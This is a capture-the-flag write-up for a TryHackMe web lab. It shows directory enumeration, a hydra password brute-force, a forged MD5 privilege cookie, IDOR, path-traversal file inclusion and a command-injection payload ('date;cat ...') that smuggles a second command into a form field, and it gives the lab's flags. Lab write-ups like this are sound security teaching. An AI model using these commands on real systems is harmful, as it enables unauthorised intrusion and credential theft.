# TryHackMe — Support Challenge Writeup

## Overview

A web application penetration test involving directory enumeration, credential brute-forcing, cookie manipulation, Insecure Direct Object Reference (IDOR), Local File Inclusion (LFI) to extract credentials, and command injection to achieve RCE.

---

## Step 1: Reconnaissance — Directory Enumeration

Used `gobuster` and `nikto` to enumerate files and directories:

```bash
gobuster dir -u http://<TARGET_IP> \
  -w /usr/share/wordlists/SecLists/Discovery/Web-Content/common.txt \
  -x php,html,txt,bak,zip \
  -t 50
```

### Key findings:

|Path|Status|Notes|
|---|---|---|
|`/index.php`|200|Login page|
|`/config.php`|200|Empty output but readable via LFI|
|`/dashboard.php`|302|Redirects to login (auth required)|
|`/api.php`|302|Redirects to login (auth required)|
|`/includes/`|301|Directory listing enabled|
|`/includes/skin.php`|200|48 bytes — skin loader|
|`/info.php`|200|phpinfo() exposed|

**Nikto** additionally flagged:

- `PHPSESSID` cookie missing `httponly` flag
- Directory indexing on `/includes/`
- `config.php` may contain credentials

---

## Step 2: Login Page Analysis

The login page at `/index.php` accepted `email` and `password` via POST. The placeholder email `help@support.thm` hinted at a valid email format.

---

## Step 3: Credential Brute-Force — Helpdesk User

Used `hydra` to brute-force the login form:

```bash
hydra -l x -P /usr/share/wordlists/rockyou.txt <TARGET_IP> \
  http-post-form \
  "/index.php:email=help@support.thm&password=^PASS^:Invalid credentials" \
  -t 4
```

**Result:** Password for `help@support.thm` found: `snoopy`

---

## Step 4: Cookie Manipulation — Elevating to IT User

After logging in, two cookies were set:

- `PHPSESSID` — session identifier
- `isITUser` — MD5 hash indicating IT user status

The value was the MD5 hash of `false`. Generating the MD5 of `true`:

```bash
echo -n "true" | md5sum
```

Replacing the `isITUser` cookie value with this hash unlocked the **IT Admin Panel** on the dashboard.

---

## Step 5: IDOR — User Enumeration via API

With the elevated cookie, the API endpoint `/user/ID` was accessible. Enumerating users:

```bash
curl -s -b "PHPSESSID=<SESSION>; isITUser=<HASH>" \
  "http://<TARGET_IP>/user/1"
```

### Users discovered:

|ID|Email|Admin|
|---|---|---|
|1|specialadmin@support.thm|true|
|2|IT@support.thm|false|
|3|help@support.thm|false|

---

## Step 6: LFI via Skin Parameter — Extracting Admin Credentials

The `skin` parameter on `dashboard.php` loads PHP files from the `skins/` directory, appending `.php` automatically. This means only `.php` files can be included — but path traversal with `../` allows reading any `.php` file on the server.

Reading `config.php` from the web root:

```bash
curl -s -b "PHPSESSID=<SESSION>; isITUser=<HASH>" \
  "http://<TARGET_IP>/dashboard.php?skin=../config"
```

**Result:** Database credentials and admin password retrieved from `config.php`.

---

## Step 7: Admin Login — Flag 1

Logged in as `specialadmin@support.thm` with the password from `config.php`.

**Flag 1 displayed on dashboard:** `THM{I_AM_ADMIN999}`

---

## Step 8: Command Injection — Flag 2

The admin dashboard exposed a dropdown form submitting a `sys` parameter to a system command. The app filtered input, only allowing `date` commands — but the filter was bypassable by prepending `date;` before the injected command:

```bash
curl -s -X POST \
  -b "PHPSESSID=<ADMIN_SESSION>" \
  --data-urlencode "sys=date;cat /home/ubuntu/user.txt" \
  "http://<TARGET_IP>/dashboard.php"
```

**Result:** Contents of `/home/ubuntu/user.txt` returned — Flag 2 retrieved.

---

## Vulnerability Summary

|Vulnerability|Location|Impact|
|---|---|---|
|Weak credentials|`/index.php`|Helpdesk account compromise|
|Insecure cookie (MD5 hash)|`isITUser` cookie|Privilege escalation to IT role|
|IDOR|`/user/ID`|Full user enumeration|
|Local File Inclusion|`dashboard.php?skin=`|Admin credential extraction|
|Command Injection|`dashboard.php` POST `sys=`|Remote Code Execution|

---

## Key Takeaways

- **Cookie values that are MD5 hashes** of simple strings (`true`/`false`) are trivially forgeable.
- **LFI that appends `.php`** can still be dangerous — target known `.php` files like `config.php` rather than system files like `/etc/passwd`.
- **IDOR** doesn't always mean write access — read access alone can leak sensitive user data.
- **Command filters** based on prefix matching are bypassable with `;` or `|` to chain commands.
- **phpinfo()** exposed in production reveals session storage paths, PHP configuration, and environment variables useful for further exploitation.